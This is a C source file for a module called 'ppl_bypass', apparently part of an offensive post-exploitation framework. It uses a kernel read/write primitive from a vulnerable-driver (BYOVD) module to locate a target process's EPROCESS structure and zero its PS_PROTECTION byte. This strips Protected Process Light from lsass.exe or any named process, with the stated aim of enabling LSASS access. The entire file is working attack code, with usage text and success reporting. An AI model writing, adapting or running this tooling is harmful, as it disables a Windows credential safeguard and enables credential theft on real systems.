#include "../../module_interface.h"
#include "../byovd/byovd.h"
#include <tlhelp32.h>

// Pull the kernel helpers + g_active_driver into this TU so the module DLL
// links standalone (no link-time dependency on byovd.dll).
#include "../byovd/kern_helpers.c"

static MODULE_INFO g_info = {
    .version     = MODULE_VERSION,
    .name        = "ppl_bypass",
    .description = "Strip Protected Process Light (PPL) via kernel R/W to enable LSASS access"
};

MODULE_API MODULE_INFO* WINAPI PRISM_GETINFO(void) { return &g_info; }
MODULE_API void WINAPI PRISM_CLEANUP(PBYTE output) { if (output) HeapFree(GetProcessHeap(), 0, output); }

// Protected Process Light (PPL) prevents standard-privilege processes from
// opening handles to protected processes (like lsass.exe when RunAsPPL is enabled).
//
// The PS_PROTECTION structure in EPROCESS controls this:
//   struct PS_PROTECTION {
//       UCHAR Type  : 3;    // PsProtectedTypeNone=0, PsProtectedTypeProtectedLight=1, PsProtectedTypeProtected=2
//       UCHAR Audit : 1;
//       UCHAR Signer : 4;  // PsProtectedSignerNone=0 ... PsProtectedSignerWinTcb=6
//   };
//
// Setting Type=0 and Signer=0 removes all protection.

extern DRIVER_OPS* g_active_driver;

static DWORD find_pid_by_name(const char* name) {
    // The build is UNICODE, so Process32First/Next resolve to the W
    // variants. Compare wide process names with _wcsicmp rather than
    // forcing a narrow szExeFile that doesn't exist at runtime.
    WCHAR wname[MAX_PATH];
    if (MultiByteToWideChar(CP_ACP, 0, name, -1, wname, MAX_PATH) == 0) return 0;

    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) return 0;

    PROCESSENTRY32W pe = { sizeof(pe) };
    DWORD pid = 0;
    if (Process32First(hSnap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, wname) == 0) {
                pid = pe.th32ProcessID;
                break;
            }
        } while (Process32Next(hSnap, &pe));
    }
    CloseHandle(hSnap);
    return pid;
}

// Read current PS_PROTECTION value
static BOOL read_protection(ULONG_PTR eprocess, BYTE* protection) {
    ULONG_PTR prot_offset = kern_get_eprocess_protection_offset();
    return g_active_driver->read(eprocess + prot_offset, protection, 1);
}

// Write zero to PS_PROTECTION (removes PPL)
static BOOL clear_protection(ULONG_PTR eprocess) {
    ULONG_PTR prot_offset = kern_get_eprocess_protection_offset();
    BYTE zero = 0;
    return g_active_driver->write(eprocess + prot_offset, &zero, 1);
}

static const char* protection_type_str(BYTE prot) {
    BYTE type = prot & 0x7;
    switch (type) {
        case 0: return "None";
        case 1: return "ProtectedLight (PPL)";
        case 2: return "Protected (PP)";
        default: return "Unknown";
    }
}

static const char* protection_signer_str(BYTE prot) {
    BYTE signer = (prot >> 4) & 0xF;
    switch (signer) {
        case 0: return "None";
        case 1: return "Authenticode";
        case 2: return "CodeGen";
        case 3: return "Antimalware";
        case 4: return "Lsa";
        case 5: return "Windows";
        case 6: return "WinTcb";
        case 7: return "WinSystem";
        default: return "Unknown";
    }
}

// Args: "<pid|lsass|process_name>"
MODULE_API DWORD WINAPI PRISM_ENTRY(PBYTE args, DWORD args_len, PBYTE* output, DWORD* output_len) {
    if (!args || args_len == 0) {
        const char* err =
            "usage: <pid|lsass|process_name.exe>\n"
            "Strips PPL protection from target process.\n"
            "Requires byovd module loaded first.";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    if (!g_active_driver) {
        const char* err = "no kernel R/W driver loaded - run byovd module first";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    char input[256];
    DWORD copy_len = min(args_len, sizeof(input) - 1);
    memcpy(input, args, copy_len);
    input[copy_len] = '\0';

    DWORD target_pid;
    if (_stricmp(input, "lsass") == 0)
        target_pid = find_pid_by_name("lsass.exe");
    else if (strstr(input, ".exe") != NULL)
        target_pid = find_pid_by_name(input);
    else
        target_pid = (DWORD)atoi(input);

    if (target_pid == 0) {
        const char* err = "target process not found";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    ULONG_PTR eprocess = kern_get_eprocess(target_pid);
    if (!eprocess) {
        char err[128];
        int len = wsprintfA(err, "failed to locate EPROCESS for PID %lu", target_pid);
        *output_len = len;
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    // Read current protection
    BYTE old_prot = 0;
    if (!read_protection(eprocess, &old_prot)) {
        const char* err = "failed to read PS_PROTECTION";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    if (old_prot == 0) {
        char result[256];
        int len = wsprintfA(result, "PID %lu is not protected (PS_PROTECTION = 0x00)", target_pid);
        *output_len = len;
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, result, *output_len);
        return MOD_SUCCESS;
    }

    // Clear protection
    if (!clear_protection(eprocess)) {
        const char* err = "failed to write PS_PROTECTION";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    // Verify
    BYTE new_prot = 0xFF;
    read_protection(eprocess, &new_prot);

    char result[512];
    int len = wsprintfA(result,
        "PPL bypass complete\n"
        "  target PID:      %lu (%s)\n"
        "  EPROCESS:        0x%llX\n"
        "  old protection:  0x%02X (Type: %s, Signer: %s)\n"
        "  new protection:  0x%02X\n"
        "  status:          %s",
        target_pid, input,
        (unsigned long long)eprocess,
        old_prot, protection_type_str(old_prot), protection_signer_str(old_prot),
        new_prot,
        (new_prot == 0) ? "SUCCESS - PPL stripped, process is now unprotected" : "PARTIAL - verify manually");

    *output_len = len;
    *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, result, *output_len);
    return MOD_SUCCESS;
}
